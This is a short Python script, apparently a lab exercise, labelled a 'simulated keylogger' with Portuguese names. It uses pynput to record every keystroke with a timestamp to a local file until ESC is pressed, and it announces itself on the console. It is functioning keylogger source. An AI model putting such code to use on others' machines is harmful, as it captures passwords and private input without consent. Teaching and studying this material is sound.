from datetime import datetime
from pathlib import Path
from pynput import keyboard

LOG_DIR = Path("lab_teste")
LOG_DIR.mkdir(exist_ok=True)
LOG_FILE = LOG_DIR / "registro_teclas_simulado.txt"


def ao_pressionar(tecla) -> bool | None:
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        representacao = tecla.char if tecla.char is not None else f"[{tecla.name}]"
    except AttributeError:
        representacao = f"[{tecla}]"

    with LOG_FILE.open("a", encoding="utf-8") as arquivo:
        arquivo.write(f"{timestamp} -> {representacao}\n")

    if tecla == keyboard.Key.esc:
        print(f"Captura encerrada. Registro salvo em: {LOG_FILE}")
        return False
    return None


if __name__ == "__main__":
    print("Keylogger simulado ativo. Digite algumas teclas e pressione ESC para parar.")
    with keyboard.Listener(on_press=ao_pressionar) as listener:
        listener.join()